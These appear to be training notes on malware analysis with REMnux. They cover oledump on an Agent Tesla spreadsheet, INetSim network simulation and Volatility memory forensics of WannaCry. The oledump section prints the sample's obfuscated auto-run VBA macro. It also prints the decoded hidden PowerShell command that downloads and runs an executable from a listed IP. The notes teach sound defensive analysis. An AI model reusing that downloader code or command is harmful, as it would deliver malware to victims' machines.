# REMnux

## Overview
Analysing suspicious software is stressful, especially during a live security incident, because the results need to be accurate. Analysts use a range of tools, machines and environments to get there.

**REMnux** is a Linux distribution built specifically for malware analysis.

- It comes with analysis tools **already installed**, so there is no manual setup.
- It gives you a **sandbox-like environment** to take malware apart without putting your main system at risk.

### Included Tools (examples)
| Tool | Purpose |
|---|---|
| **Volatility** | Memory forensics |
| **YARA** | Pattern and signature-based malware detection |
| **Wireshark** | Network traffic analysis |
| **oledump** | Analysing OLE2 / Office documents and VBA macros |
| **INetSim** | Simulating internet services so malware can be watched safely |

---

# Oledump

## What is Oledump?
**oledump.py** is a Python tool for analysing **OLE2 files**, also called Structured Storage or Compound File Binary Format. It is used for static analysis of suspicious Office documents, mainly to find and extract **VBA macros**.

- **OLE (Object Linking and Embedding)** is a Microsoft technology.
- OLE2 files can hold several kinds of data in one file, such as documents, spreadsheets and presentations.
- Uses: forensic analysis and malware detection.

---

## Basic Usage
```bash
oledump.py agenttesla.xlsm
```
```
A: xl/vbaProject.bin
 A1:       468 'PROJECT'
 A2:        62 'PROJECTwm'
 A3: m     169 'VBA/Sheet1'
 A4: M     688 'VBA/ThisWorkbook'
 A5:         7 'VBA/_VBA_PROJECT'
 A6:       209 'VBA/dir'
```
- In `.xlsm` files, VBA code is stored in `xl/vbaProject.bin`. Oledump labels it with an index such as `A`.
- Each **index + number** (A1, A2, ...) is a **data stream**.

### Stream Indicators
| Indicator | Meaning |
|---|---|
| `M` | Stream contains a **macro** with code (investigate this one) |
| `m` | Macro stream with only attributes and no real code |
| (blank) | No macro |

---

## Key Options
| Option | Purpose |
|---|---|
| `-s <n>` | **Select** a stream to examine, e.g. `-s 4` for A4 (`-s` = `--select`) |
| `--vbadecompress` | Decompress VBA macro code into readable source |

```bash
# View stream 4 as a hex dump
oledump.py agenttesla.xlsm -s 4

# Decompress the VBA so it's readable
oledump.py agenttesla.xlsm -s 4 --vbadecompress
```
Without `--vbadecompress`, the output is a hex dump that is hard to read.

---

## Example: agenttesla.xlsm

### Decompressed Macro (shortened)
```vb
Private Sub Workbook_Open()
Sqtnew = "^p*o^*w*e*r*s^^*h*e*l^*l* ... "
Sqtnew = Replace(Sqtnew, "*", "")
Sqtnew = Replace(Sqtnew, "^", "")
Set Mggcbnuad = CreateObject("WScript.Shell")
Set MggcbnuadExec = Mggcbnuad.Exec(Sqtnew)
```
- `Workbook_Open()` runs **automatically when the file is opened**.
- The command is **obfuscated** with `*` and `^` characters, which the script strips out at runtime.
- `WScript.Shell` is used to run the cleaned-up command.

### Deobfuscating with CyberChef
Use the **Find / Replace** operation twice, both times as a **SIMPLE STRING** with an empty Replace box:
1. Find `*` and replace with nothing
2. Find `^` and replace with nothing

### Decoded PowerShell
```powershell
powershell -WindowStyle hidden -executionpolicy bypass;
$TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' } -PassThru;
Invoke-WebRequest -Uri "http://193.203.203.67/rt/Doc-3737122pdf.exe" -OutFile $TempFile;
Start-Process $TempFile;
```

### Breakdown
| Command | What it does |
|---|---|
| `-WindowStyle hidden` | Hides the PowerShell window from the user |
| `-executionpolicy bypass` | Ignores the execution policy so any script can run |
| `GetTempFileName()` + `Rename-Item` | Creates a temp file and renames `.tmp` to `.exe` |
| `Invoke-WebRequest` | Downloads a file from the internet |
| `-Uri` | URL to download from: `http://193.203.203.67/rt/` |
| `-OutFile` | Where to save the download: `$TempFile` |
| `Start-Process` | Runs the downloaded file |

### Summary
1. The user opens `agenttesla.xlsm`.
2. The macro runs automatically through `Workbook_Open()`.
3. VBA removes the obfuscation and runs hidden PowerShell.
4. PowerShell downloads `Doc-3737122pdf.exe` from `193.203.203.67`.
5. The payload is saved to a temp file and run.

This is a **downloader / dropper** technique. The obfuscation and the hidden window help it avoid early detection.

### IOCs
| Type | Value |
|---|---|
| IP | `193.203.203.67` |
| URL | `http://193.203.203.67/rt/Doc-3737122pdf.exe` |
| Payload | `Doc-3737122pdf.exe` |

## INetSim

### What is INetSim?
**INetSim (Internet Services Simulation Suite)** is a REMnux tool that **simulates real internet services**. It lets you watch malware's network activity during **dynamic analysis** without building real infrastructure or letting the malware reach the internet.

It simulates services such as DNS, HTTP/HTTPS, FTP/FTPS, SMTP/SMTPS and POP3/POP3S.

---

### Setup on REMnux

**1. Find the machine's IP address**
```bash
ifconfig
```
The IP also shows in the prompt, e.g. `ubuntu@10.128.150.254`.

**2. Edit the config file**
```bash
sudo nano /etc/inetsim/inetsim.conf
```
Find this line:
```
#dns_default_ip  0.0.0.0
```
Remove the `#` and set it to the REMnux IP:
```
dns_default_ip  10.128.150.254
```
Save with `Ctrl + O`, press Enter, then exit with `Ctrl + X`.

**3. Check the change worked**
```bash
cat /etc/inetsim/inetsim.conf | grep dns_default_ip
```

**4. Start INetSim**
```bash
sudo inetsim
```
- Look for **`Simulation running`** at the end of the output.
- It lists every service it starts, e.g. `dns_53_tcp_udp`, `https_443_tcp`, `smtp_25_tcp`, `ftp_21_tcp`.

---

### Simulating Malware Network Behaviour (AttackBox)
1. Open a browser and go to `https://<REMnux-IP>`. Accept the certificate warning (Advanced → Accept the Risk) to reach the INetSim homepage.
2. Pretend to be malware downloading a second-stage payload:
```bash
sudo wget https://10.128.150.254/second_payload.zip --no-check-certificate
sudo wget https://10.128.150.254/second_payload.ps1 --no-check-certificate
```
- `--no-check-certificate` skips the check of INetSim's **self-signed** certificate.
- The downloaded files are **fake**. INetSim sends back placeholder content (e.g. `second_payload.ps1` just opens the INetSim homepage).

**Why do this?** Malware often contacts a server or URL to download a **secondary payload**. INetSim lets you watch that safely.

---

### Connection Report
When you stop INetSim, it writes a report of every connection it captured.

- Default location: `/var/log/inetsim/report/`
- Read it with:
```bash
sudo cat /var/log/inetsim/report/report.<PID>.txt
```

**Example entries:**
```
HTTPS connection, method: GET, URL: https://10.128.150.254/test.exe, file name: /var/lib/inetsim/http/fakefiles/sample_gui.exe
HTTPS connection, method: GET, URL: https://10.128.150.254/second_payload.zip, file name: /var/lib/inetsim/http/fakefiles/sample.html
```

**The report shows:**
- Timestamps
- Protocol (e.g. HTTPS)
- Method (e.g. GET)
- The URL that was requested
- The fake file INetSim sent back

### Key Paths
| Path | Purpose |
|---|---|
| `/etc/inetsim/inetsim.conf` | Config file |
| `/var/log/inetsim/` | Logs |
| `/var/log/inetsim/report/` | Connection reports |
| `/var/lib/inetsim/http/fakefiles/` | Fake files served to clients |

## Memory Investigation: Evidence Preprocessing (Volatility)

### What is Evidence Preprocessing?
A common digital forensics practice: **run tools over the evidence ahead of time and save the output** to text or JSON. This lets analysts search and analyse faster later on.

For memory images, the main tool is **Volatility**, which comes with REMnux. This room uses **Volatility 3**.

---

### Basic Syntax
```bash
vol3 -f <memory_image> <plugin>
```
Example:
```bash
vol3 -f wcry.mem windows.pstree.PsTree
```
Each plugin takes about 2–3 minutes to run.

### Key Windows Plugins
| Plugin | Purpose |
|---|---|
| `windows.pstree.PsTree` | Lists processes as a **tree** based on parent process ID (PPID) |
| `windows.pslist.PsList` | Lists **currently active** processes |
| `windows.cmdline.CmdLine` | Shows each process's **command-line arguments** |
| `windows.filescan.FileScan` | Scans for **file objects** in memory |
| `windows.dlllist.DllList` | Lists **loaded modules (DLLs)** |
| `windows.psscan.PsScan` | **Scans** for processes, including ones that have exited or are hidden |
| `windows.malfind.Malfind` | Finds memory ranges that may contain **injected code** |

---

### Findings from wcry.mem (WannaCry)

**Suspicious process tree:**
```
explorer.exe (1636)
└── tasksche.exe (1940)
    └── @WanaDecryptor@ (740)
```

**CmdLine:**
- `tasksche.exe` runs from `C:\Intel\ivecuqmanpnirkt615\tasksche.exe`, which is an unusual location.

**FileScan (WannaCry artefacts):**
- `\Intel\ivecuqmanpnirkt615\` contains `tasksche.exe`, `@WanaDecryptor@.exe`, `taskse.exe`, `taskdl.exe`, and `.wnry` files (`b.wnry`, `c.wnry`, `s.wnry`, `t.wnry`, `u.wnry`, `msg\m_*.wnry`)
- Encrypted files with the `.WNCRY` extension (e.g. `butterfly.bmp.WNCRY`, `chess.bmp.WNCRY`)
- Prefetch files: `@WANADECRYPTOR@.EXE-06F053F5.pf`, `TASKDL.EXE-01687054.pf`, `TASKSE.EXE-02A1B304.pf`

**PsScan vs PsList:**
- PsScan also finds processes that had **already exited**, such as `taskdl.exe`, `taskse.exe` and extra `@WanaDecryptor@` instances, all with parent `tasksche.exe` (1940). PsList doesn't show these.

---

### Bulk Preprocessing with a Loop
```bash
for plugin in windows.malfind.Malfind windows.psscan.PsScan windows.pstree.PsTree windows.pslist.PsList windows.cmdline.CmdLine windows.filescan.FileScan windows.dlllist.DllList; do vol3 -q -f wcry.mem $plugin > wcry.$plugin.txt; done
```
| Part | Meaning |
|---|---|
| `for plugin in ...` | Loops through each plugin name, stored in `$plugin` |
| `-q` | **Quiet mode**, so no progress is shown |
| `-f` | The memory image file to read |
| `> wcry.$plugin.txt` | Saves each plugin's output to its own file, e.g. `wcry.windows.pslist.PsList.txt` |

Nothing prints to the terminal. The output files appear in the current directory.

---

### Preprocessing with strings
```bash
strings wcry.mem > wcry.strings.ascii.txt
strings -e l wcry.mem > wcry.strings.unicode_little_endian.txt
strings -e b wcry.mem > wcry.strings.unicode_big_endian.txt
```
| Option | Extracts |
|---|---|
| (none) | ASCII strings |
| `-e l` | 16-bit **little-endian** strings |
| `-e b` | 16-bit **big-endian** strings |

All three formats can turn up useful information about the system.

**Goal:** the evidence is processed ahead of time, so any analyst can search and analyse it quickly.
